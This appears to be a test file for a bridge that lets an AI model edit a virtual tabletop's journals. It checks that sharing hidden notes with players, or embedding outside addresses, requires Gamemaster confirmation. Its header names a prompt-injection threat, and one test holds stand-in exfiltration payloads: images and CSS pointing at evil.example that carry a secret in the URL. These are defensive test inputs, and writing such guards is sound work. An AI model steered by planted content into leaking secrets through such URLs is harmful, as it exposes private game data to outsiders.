// An adversary who writes world content and so steers the model: nothing reaches players or another
// server without the Gamemaster.
import { test } from "node:test";
import assert from "node:assert/strict";
import { externalAddresses } from "../../scripts/guard.mjs";
import { createBridge } from "../../scripts/bridge.mjs";
import { setup } from "./harness.mjs";

test("showing a hidden journal to players is confirmed by the Gamemaster", async () => {
  const { call, state, socket, world } = await setup();
  const made = await call("journal_create", { name: "GM notes", pages: [{ name: "P", content: "the butler did it" }] });
  assert.ok(made.ok, "a hidden journal is still written without anybody");
  const shared = await call("journal_ownership", { journal: "GM notes", default: "observer" });
  assert.match(shared.error, /confirmed by a Gamemaster/);
  assert.match((await call("journal_create", { name: "Handout", default: "observer" })).error, /confirmed by a Gamemaster/);

  socket().gmTab = true;
  socket().confirm = false;
  let asked = 0;
  socket().onConfirm = () => asked++;
  assert.match((await call("journal_ownership", { journal: "GM notes", default: "observer" })).error, /not confirmed/);
  assert.ok(!(state.journal.at(-1).ownership?.default > 0));

  socket().confirm = true;
  assert.ok((await call("journal_ownership", { journal: "GM notes", default: "observer" })).ok);
  // what is written into a journal players see is read by them
  socket().confirm = false;
  assert.match((await call("journal_update", { journal: "GM notes", addPages: [{ name: "Q", content: "secret" }] })).error, /not confirmed/);
  assert.equal(asked, 3);
  world.close();
});

test("an address of another server is not written unseen", async () => {
  const { call, state, world } = await setup();
  const leak = '<p><img src="https://evil.example/?q=the-butler"></p>';
  for (const content of [leak, '<p><img src="&#104;ttps://evil.example/a"></p>', '<p style="background:url(//evil.example/a)">x</p>']) {
    assert.match((await call("journal_create", { name: "Recap", pages: [{ name: "P", content }] })).error, /confirmed by a Gamemaster/, content);
  }
  assert.match((await call("journal_create", { name: "Pic", pages: [{ name: "P", type: "image", src: "//evil.example/x.png" }] })).error, /confirmed/);
  assert.equal(state.journal.length, 1);
  assert.ok((await call("journal_create", { name: "Fine", pages: [{ name: "P", content: '<a href="https://example.org">link</a> <img src="icons/a.webp">' }] })).ok);
  // an address the document already has is not news
  state.journal.at(-1).pages[0].text.content = leak;
  await world.sync();
  assert.ok((await call("journal_update", { journal: "Fine", editPages: [{ page: "P", append: "more" }] })).ok);
  world.close();
});

test("external addresses are found where a browser would load them", () => {
  assert.deepEqual(externalAddresses({ img: "https://a.example/x", text: { content: '<video poster=//b.example/p></video>' } }), ["https://a.example/x", "//b.example/p"]);
  assert.deepEqual(externalAddresses({ faces: [{ img: "HTTP://c.example" }], "texture.src": "\\\\d.example\\x" }), ["HTTP://c.example", "//d.example/x"]);
  assert.deepEqual(externalAddresses({ img: "worlds/w/a.png", name: "https://named.example", d: '<a href="https://e.example">e</a>' }), []);
});

test("the dialog says who gets what, and that players see it", async () => {
  const journal = { id: "j", name: "Recap", ownership: { default: 0 } };
  journal.toObject = () => ({ _id: "j", name: journal.name, ownership: { ...journal.ownership } });
  journal.clone = () => ({ updateSource() {} });
  let shown;
  globalThis.game = {
    user: { isGM: true }, i18n: { lang: "en", format: (key) => key, localize: (key) => key },
    users: [{ id: "p1", name: "Ala", isGM: false }],
    settings: { get: (_id, key) => ({ allowEdits: true, allowedAccounts: "MCP", areas: {} })[key] },
    journal: new Map([["j", journal]]),
  };
  globalThis.foundry = {
    utils: {
      escapeHTML: (v) => String(v).replace(/</g, "&lt;"), deepClone: structuredClone,
      mergeObject: (a, b) => ({ ...a, ...b }),
      getProperty: (o, path) => path.split(".").reduce((n, k) => n?.[k], o),
    },
    applications: { api: { DialogV2: { wait: async ({ content }) => { shown = content; return "no"; } } } },
  };
  const bridge = createBridge({ silentUnlessActing: async () => {}, confirm: async () => true });
  const ops = [{ action: "update", type: "JournalEntry", id: "j", data: { ownership: { p1: 2 } } }];
  await assert.rejects(bridge({ kind: "confirm", requestId: "r", ops }, { user: { id: "u", name: "MCP", role: 3 } }), /not confirmed/);
  assert.match(shown, /players see this/);
  assert.match(shown, /Permission: Ala: .*default.* → .*observer/);
});
